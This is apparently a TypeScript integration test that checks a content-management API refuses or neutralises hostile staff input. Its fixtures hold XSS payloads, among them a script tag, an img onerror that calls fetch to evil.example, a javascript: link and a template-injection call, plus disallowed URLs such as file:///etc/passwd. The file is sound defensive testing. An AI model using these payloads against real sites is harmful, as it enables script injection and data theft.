import { ContentManagementDetailResponseSchema } from '@app/content-contracts/content-management-detail';
import { ContentManagementListResponseSchema } from '@app/content-contracts/content-management-list';
import { ContentRevisionPreviewResponseSchema } from '@app/content-contracts/content-revision-preview';
import { Effect, Schema } from 'effect';
import { describe, expect, it } from 'effect-rstest';
import { randomUUID } from 'node:crypto';

import {
  assetRef,
  blockVariantRef,
  contentRef,
  linkTo,
  otherTenantId,
  paragraph,
  productRef,
  toUrl,
  words,
} from '../../../../packages/content-contracts/tests/support/document.fixture.ts';
import { makeContentApiRuntime } from '../../api/index.ts';
import { CreateContentResultSchema, SaveRevisionResultSchema } from '../../shared/action-contracts.ts';
import { captureConsoleOutput } from '../support/console-output.fixture.ts';
import { publishedPage } from '../support/content-http.fixture.ts';
import { acceptedBody, mountContent, nativeServices } from '../support/production-http.fixture.ts';
import type { ContentResponse } from '../support/production-http.fixture.ts';
import { CONTENT_CAPABILITIES, grantContentCapabilities } from '../support/roles.fixture.ts';
import { tablesHolding } from '../support/stored-text.fixture.ts';

/*
 * What a staff caller can send through the production HTTP assembly: markup stays plain text, and nothing executable,
 * misleading, oversized, foreign or unknown is stored, echoed back in a problem or printed.
 */

/** Unique per run, so a row an earlier run left in the database is never counted. */
const HOSTILE = `Hostile-${randomUUID()}`;
const MARKUP = [
  `<script>alert('${HOSTILE}')</script>`,
  `<img src=x onerror="fetch('//evil.example/${HOSTILE}')">`,
  `[${HOSTILE}](${['javascript', 'alert(1)'].join(':')})`,
  `{{constructor.constructor('${HOSTILE}')()}}`,
  `&lt;b&gt;${HOSTILE}`,
];

/** Control characters, direction overrides and isolates, and a lone surrogate. */
const UNSAFE_CHARACTERS = [0x00, 0x07, 0x0d, 0x1b, 0x7f, 0x85, 0x20_2a, 0x20_2e, 0x20_66, 0x20_69, 0xd8_00].map(
  (code) => `${HOSTILE}${String.fromCodePoint(code)}x`,
);

/** Assembled, so this file holds no script URL itself. */
const scriptUrl = (scheme: string) => `${scheme}:alert(1)`;

const UNLISTED_URLS = [
  scriptUrl('javascript'),
  scriptUrl('JavaScript'),
  'data:text/html;base64,PHNjcmlwdD4=',
  'vbscript:msgbox',
  'file:///etc/passwd',
  'ftp://example.org/file',
  'http://example.org/page',
  'HTTPS://example.org/page',
  '//example.org/page',
  '/relative',
  'https://user:secret@example.org/',
  'https://example.org@evil.example/',
  'https://192.0.2.7/',
  'https://[2001:db8::1]/',
  'https://example.org:8443/',
  String.raw`https://example.org\@evil.example/`,
  'https://exa mple.org/',
  'https://example.org/\u000A',
  'https://%65xample.org/',
];

const titled = (title: string) => ({ blocks: [], title });
const withBlocks = (...blocks: readonly Schema.Json[]) => ({ blocks, title: HOSTILE });
const many = <Value>(count: number, value: (index: number) => Value) =>
  Array.from({ length: count }, (_, index) => value(index));

const asJson = <Value>(value: Value) => Schema.decodeUnknownSync(Schema.Json)(value);
const asJsonObject = <Value>(value: Value) =>
  Schema.decodeUnknownSync(Schema.Record(Schema.String, Schema.Json))(value);

/** Documents the closed schema refuses as a whole request. */
const MALFORMED_DOCUMENTS: readonly (readonly [string, Schema.Json])[] = [
  ...UNSAFE_CHARACTERS.map((title, index) => [`unsafe title ${index}`, titled(title)] as const),
  ...UNSAFE_CHARACTERS.map(
    (text, index) => [`unsafe span ${index}`, asJson(withBlocks(asJson(paragraph('p', words(text)))))] as const,
  ),
  ...UNLISTED_URLS.map(
    (url, index) =>
      [`link ${index}`, asJson(withBlocks(asJson(paragraph('p', words('x'), linkTo(toUrl(url))))))] as const,
  ),
  ['too many blocks', asJson(withBlocks(...many(401, (index) => asJson(paragraph(`p${index}`)))))],
  ['too many items', withBlocks({ blockId: 'l', items: many(201, () => [asJson(words('x'))]), type: 'bulletList' })],
  ['too many spans', asJson(withBlocks(asJson(paragraph('p', ...many(501, () => words('x'))))))],
  ['too long a span', asJson(withBlocks(asJson(paragraph('p', words('x'.repeat(10_001))))))],
  ['too long a title', titled('x'.repeat(301))],
  ['too many links', asJson(withBlocks(asJson(paragraph('p', ...many(201, () => linkTo(toUrl()))))))],
  [
    'too large a document',
    asJson(withBlocks(...many(60, (index) => asJson(paragraph(`p${index}`, words('x'.repeat(10_000))))))),
  ],
  ['an unknown block type', withBlocks({ blockId: 'h', html: `<b>${HOSTILE}</b>`, type: 'html' })],
  ['raw HTML beside text', withBlocks({ ...asJsonObject(paragraph('p')), html: `<b>${HOSTILE}</b>` })],
  ['a script member', { ...titled(HOSTILE), script: 'alert(1)' }],
  [
    'a media URL instead of an asset',
    withBlocks({ blockId: 'm', type: 'mediaPlacement', url: 'https://example.org/a.png' }),
  ],
  [
    'a URL as the asset reference',
    withBlocks({ assetRef: 'https://example.org/a.png', blockId: 'm', type: 'mediaPlacement' }),
  ],
  [
    'a media URL beside the asset',
    withBlocks({ assetRef: asJson(assetRef()), blockId: 'm', type: 'mediaPlacement', url: 'https://example.org' }),
  ],
  [
    'a file version inside the asset reference',
    withBlocks({ assetRef: asJson({ ...assetRef(), version: 2 }), blockId: 'm', type: 'mediaPlacement' }),
  ],
  [
    'an address inside the asset reference',
    withBlocks({
      assetRef: asJson({ ...assetRef(), url: 'https://example.org/a.png' }),
      blockId: 'm',
      type: 'mediaPlacement',
    }),
  ],
  [
    'another owner as the asset',
    withBlocks({
      assetRef: { ...assetRef(), moduleId: 'commerce.content' },
      blockId: 'm',
      type: 'mediaPlacement',
    }),
  ],
];

const statusOf = ({ status }: ContentResponse) => status;

describe('Content hostile input over the production HTTP assembly', () => {
  it.live(
    '1459-S10 stores markup only as inert text and refuses unsafe, unlisted, oversized, foreign and unknown input',
    () =>
      Effect.gen(function* hostile() {
        const output = yield* captureConsoleOutput;
        const content = yield* mountContent(makeContentApiRuntime);
        const { administrator, fixture, post, read } = content;
        const { manager, tenantId } = fixture;
        yield* grantContentCapabilities(fixture, [
          { capabilityKeys: CONTENT_CAPABILITIES, principalId: manager.principalId },
        ]);
        const page = yield* publishedPage(content, manager);
        const { contentId, variantId } = page;
        const target = { contentId, expectedHeadRevisionId: page.revisionId, variantId };
        const save = (document: Schema.Json, extra: Readonly<Record<string, Schema.Json>> = {}) =>
          post(manager, 'save-revision', { ...target, ...extra, document });
        const detail = Effect.gen(function* currentDetail() {
          const response = yield* read(manager, 'content-management-detail', { contentId });
          return yield* acceptedBody(ContentManagementDetailResponseSchema, response);
        });
        const before = yield* detail;
        const refusals: ContentResponse[] = [];
        const refused = <Failure, Requirements>(attempt: Effect.Effect<ContentResponse, Failure, Requirements>) =>
          attempt.pipe(
            Effect.tap((response) =>
              Effect.sync(() => {
                refusals.push(response);
              }),
            ),
          );

        for (const [name, document] of MALFORMED_DOCUMENTS) {
          const response = yield* refused(save(document));
          expect({ name, status: response.status }).toEqual({ name, status: 400 });
        }

        // The same rules hold outside the document.
        const malformed = yield* Effect.forEach(
          [
            save(titled('Fine'), { editorialNote: UNSAFE_CHARACTERS[0] ?? '' }),
            save(titled('Fine'), { editorialNote: 'x'.repeat(10_001) }),
            save(titled('Fine'), { html: HOSTILE }),
            post(manager, 'create-content', { internalName: UNSAFE_CHARACTERS[6] ?? '', kind: 'PAGE' }),
            post(manager, 'create-content', { internalName: 'x'.repeat(301), kind: 'PAGE' }),
            post(manager, 'create-content', { internalName: HOSTILE, kind: 'SCRIPT' }),
            post(manager, 'create-content', { internalName: HOSTILE, kind: 'PAGE', tenantId: otherTenantId }),
            post(manager, 'create-variant', { contentId, language: `<${HOSTILE}>`, scope: { kind: 'TENANT' } }),
            post(manager, 'change-selection', {
              choice: 'NONE',
              expectedVersion: 0,
              language: 'cs',
              target: { kind: 'TENANT' },
              use: { useKey: `About ${HOSTILE}` },
            }),
            post(manager, 'change-selection', {
              choice: 'NONE',
              expectedVersion: 0,
              language: 'cs',
              target: { kind: 'TENANT' },
              use: { path: HOSTILE, useKey: 'about-us' },
            }),
            read(manager, 'content-revision-preview', { ...page, title: HOSTILE }),
            read(manager, 'content-management-list', { limit: 101 }),
            read(manager, 'content-selection-list', { limit: 101 }),
            read(manager, 'content-external-domains', { limit: 101 }),
            read(manager, 'content-external-domains', { afterHost: scriptUrl('javascript') }),
          ],
          refused,
          { concurrency: 1 },
        );
        expect(malformed.map(statusOf)).toEqual(malformed.map(() => 400));

        // A character the database cannot hold is a malformed request, never an outage that invites a retry.
        const nul = String.fromCodePoint(0);
        const unstorable = yield* Effect.forEach(
          [
            read(manager, 'content-selection-list', { subjectKey: `a${nul}|b` }),
            read(manager, 'content-selection-list', {
              subjectKey: `commerce.catalog.product|${randomUUID()}${nul}`,
            }),
            read(manager, 'content-selection-list', { useKey: `about${nul}` }),
            read(manager, 'content-selection-list', { language: `cs${nul}` }),
            read(manager, 'content-selection-list', {
              target: { channel: 'B2C', kind: 'STOREFRONT', storefrontAppId: `shop${nul}` },
            }),
            read(manager, 'content-external-domains', { afterHost: `example${nul}.org` }),
          ],
          refused,
          { concurrency: 1 },
        );
        expect(unstorable.map(statusOf)).toEqual(unstorable.map(() => 400));

        // Another Tenant's record is refused wherever a reference can be written, before anything is stored.
        const foreign = <Reference extends { readonly tenantId: string }>(reference: Reference) =>
          asJson({ ...reference, tenantId: otherTenantId });
        const foreignRefused = yield* Effect.forEach(
          [
            save({ blocks: [], title: HOSTILE, titleSubjects: [foreign(productRef())] }),
            save(
              withBlocks(
                asJson(
                  paragraph(
                    'p',
                    words('x'),
                    linkTo({ contentRef: foreign(contentRef()), type: 'content', useKey: 'u' }),
                  ),
                ),
              ),
            ),
            save(
              withBlocks(
                asJson(paragraph('p', words('x'), linkTo({ productRef: foreign(productRef()), type: 'product' }))),
              ),
            ),
            save(withBlocks({ assetRef: foreign(assetRef()), blockId: 'm', type: 'mediaPlacement' })),
            save(withBlocks({ blockId: 'r', blockVariantRef: foreign(blockVariantRef()), type: 'blockReference' })),
            post(manager, 'create-content', {
              internalName: HOSTILE,
              kind: 'MARKETING_COPY',
              subject: foreign(productRef()),
            }),
            post(manager, 'change-selection', {
              choice: 'NONE',
              expectedVersion: 0,
              language: 'cs',
              target: { kind: 'TENANT' },
              use: { subject: foreign(productRef()), useKey: 'about-us' },
            }),
          ],
          refused,
          { concurrency: 1 },
        );
        expect(foreignRefused.map(statusOf)).toEqual(foreignRefused.map(() => 422));
        expect(foreignRefused.map(({ body }) => body)).toEqual(
          foreignRefused.map(() => expect.objectContaining({ code: 'foreign_tenant_reference' })),
        );
        // An own reference that names nothing usable is refused too, not stored for later.
        const dangling = yield* refused(
          save(
            withBlocks({
              blockId: 'r',
              blockVariantRef: asJson({ ...blockVariantRef(), tenantId }),
              type: 'blockReference',
            }),
          ),
        );
        expect(dangling.status).toBe(422);

        // No refusal repeats what was sent, and none of it was stored or printed.
        expect(refusals.filter(({ text }) => text.includes(HOSTILE))).toEqual([]);
        expect(yield* detail).toEqual(before);
        const listed = yield* acceptedBody(
          ContentManagementListResponseSchema,
          yield* read(manager, 'content-management-list', {}),
        );
        expect(listed.contents).toHaveLength(1);
        expect(yield* tablesHolding(administrator, [HOSTILE])).toEqual([]);
        expect(yield* output).not.toContain(HOSTILE);

        // Markup is ordinary text: stored as written, returned as written, interpreted nowhere.
        const [title = '', ...rest] = MARKUP;
        const markup = {
          blocks: rest.map((text, index) => paragraph(`p${index}`, words(text))),
          title,
        };
        const saved = yield* save(asJson(markup), { editorialNote: title });
        const { revisionId } = yield* acceptedBody(SaveRevisionResultSchema, saved);
        const shown = yield* read(manager, 'content-revision-preview', { contentId, revisionId, variantId });
        const preview = yield* acceptedBody(ContentRevisionPreviewResponseSchema, shown);
        expect(preview.revision.document).toEqual(markup);
        expect(preview.revision.editorialNote).toBe(title);
        const named = yield* post(manager, 'create-content', { internalName: title, kind: 'PAGE' });
        yield* acceptedBody(CreateContentResultSchema, named);
        expect(shown.contentType).toContain('application/json');
        // The markup is held where text is held: Content's own rows and, once OntOS staff search has indexed the
        // Content's internal name (asynchronously), its search entry as text. No other Core row, signal or table.
        expect(
          (yield* tablesHolding(administrator, [HOSTILE])).filter(
            (table) => table !== 'core.search_structured_entries',
          ),
        ).toEqual(['content.content', 'content.content_revision']);
        expect(yield* output).not.toContain(HOSTILE);
      }).pipe(Effect.scoped, Effect.provide(nativeServices)),
    120_000,
  );
});
